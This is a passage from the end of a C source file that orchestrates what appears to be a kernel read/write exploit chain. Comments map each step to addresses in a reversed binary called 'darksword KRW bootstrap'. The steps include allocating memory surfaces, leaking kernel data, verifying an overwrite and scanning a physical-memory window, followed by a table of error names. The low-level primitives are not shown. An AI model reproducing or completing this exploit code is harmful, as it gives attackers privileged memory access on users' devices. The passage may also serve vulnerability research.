}

/* ------------------------------------------------------------------ */
/* Orchestration                                                       */
/* ------------------------------------------------------------------ */

ax_physrw_status_t ax_physrw_bootstrap_run(ax_physrw_bootstrap_t *st,
                                           ax_physrw_prefs_hook_t prefs,
                                           void *ctx)
{
    ax_physrw_status_t rc;

    if (!st) {
        return AX_PHYSRW_ERR_ARG;
    }

    /* 0x10050c5d8 — darksword KRW bootstrap reads the prefs dictionary.
     * Parsing stays outside this module; the hook is where it lands. */
    if (prefs) {
        rc = prefs(ctx, st);
        if (rc != AX_PHYSRW_OK) {
            return rc;
        }
    }

    if ((rc = ax_physrw_temp_files(st)) != AX_PHYSRW_OK) {
        goto rollback;
    }
    if ((rc = ax_physrw_surface_a(st)) != AX_PHYSRW_OK) {
        goto rollback;
    }
    /* 0x10050c94c — the orchestrator runs the self-test a second time after
     * allocating the 0xf00-byte window buffers. */
    if ((rc = ax_physrw_surface_a(st)) != AX_PHYSRW_OK) {
        goto rollback;
    }
    /* 0x10050c9e8 — big surface first (0x40000000 in the orchestrator). */
    if ((rc = ax_physrw_surface_b(st, AX_PHYSRW_SURFACE_B_SIZE_BIG, 0)) != AX_PHYSRW_OK) {
        goto rollback;
    }
    /* 0x10050cb54 — the leak happens before the verify in the original. */
    if ((rc = ax_physrw_leak(st)) != AX_PHYSRW_OK) {
        goto rollback;
    }
    /* 0x10050cd68 — 32 MiB surface, then the OVERWRITE verify. */
    if ((rc = ax_physrw_surface_b(st, AX_PHYSRW_SURFACE_B_SIZE_SMALL, 0)) != AX_PHYSRW_OK) {
        goto rollback;
    }
    if ((rc = ax_physrw_verify_map(st)) != AX_PHYSRW_OK) {
        goto rollback;
    }
    return AX_PHYSRW_OK;

rollback:
    ax_physrw_bootstrap_release(st);
    return rc;
}

ax_physrw_status_t ax_physrw_bootstrap_run_full(ax_physrw_bootstrap_t *st,
                                                ax_physrw_prefs_hook_t prefs,
                                                void *ctx, int window_fd,
                                                uint64_t window_off,
                                                uint8_t *window,
                                                uint8_t *scratch)
{
    ax_physrw_status_t rc = ax_physrw_bootstrap_run(st, prefs, ctx);

    if (rc != AX_PHYSRW_OK) {
        return rc;
    }

    /* 0x10050cde0 — window search; 0x10050cf68 releases the ports. */
    rc = ax_physrw_scan_window(st, window_fd, window_off, window, scratch);
    ax_physrw_release_ports(st);
    if (rc != AX_PHYSRW_OK) {
        ax_physrw_bootstrap_release(st);
    }
    return rc;
}

const char *ax_physrw_status_name(ax_physrw_status_t status)
{
    switch (status) {
    case AX_PHYSRW_OK:                  return "OK";
    case AX_PHYSRW_ERR_ARG:             return "ERR_ARG";
    case AX_PHYSRW_ERR_TEMP_PATH:       return "ERR_TEMP_PATH";
    case AX_PHYSRW_ERR_TEMP_OPEN:       return "ERR_TEMP_OPEN";
    case AX_PHYSRW_ERR_SURFACE:         return "ERR_SURFACE";
    case AX_PHYSRW_ERR_SURFACES_FULL:   return "ERR_SURFACES_FULL";
    case AX_PHYSRW_ERR_MEM_ENTRY:       return "ERR_MEM_ENTRY";
    case AX_PHYSRW_ERR_MAP:             return "ERR_MAP";
    case AX_PHYSRW_ERR_PWRITEV:         return "ERR_PWRITEV";
    case AX_PHYSRW_ERR_VERIFY:          return "ERR_VERIFY";
    case AX_PHYSRW_ERR_SOCKET:          return "ERR_SOCKET";
    case AX_PHYSRW_ERR_FILEPORT:        return "ERR_FILEPORT";
    case AX_PHYSRW_ERR_HANDLES_FULL:    return "ERR_HANDLES_FULL";
    case AX_PHYSRW_ERR_PREFS:           return "ERR_PREFS";
    case AX_PHYSRW_ERR_TEMP_CREATE:     return "ERR_TEMP_CREATE";
    case AX_PHYSRW_ERR_KEY_INVALID:     return "ERR_KEY_INVALID";
    case AX_PHYSRW_ERR_KEYS_FULL:       return "ERR_KEYS_FULL";
    case AX_PHYSRW_ERR_SCAN:            return "ERR_SCAN";
    case AX_PHYSRW_ERR_SOCKOPT:         return "ERR_SOCKOPT";
    }
    return "ERR_UNKNOWN";
}
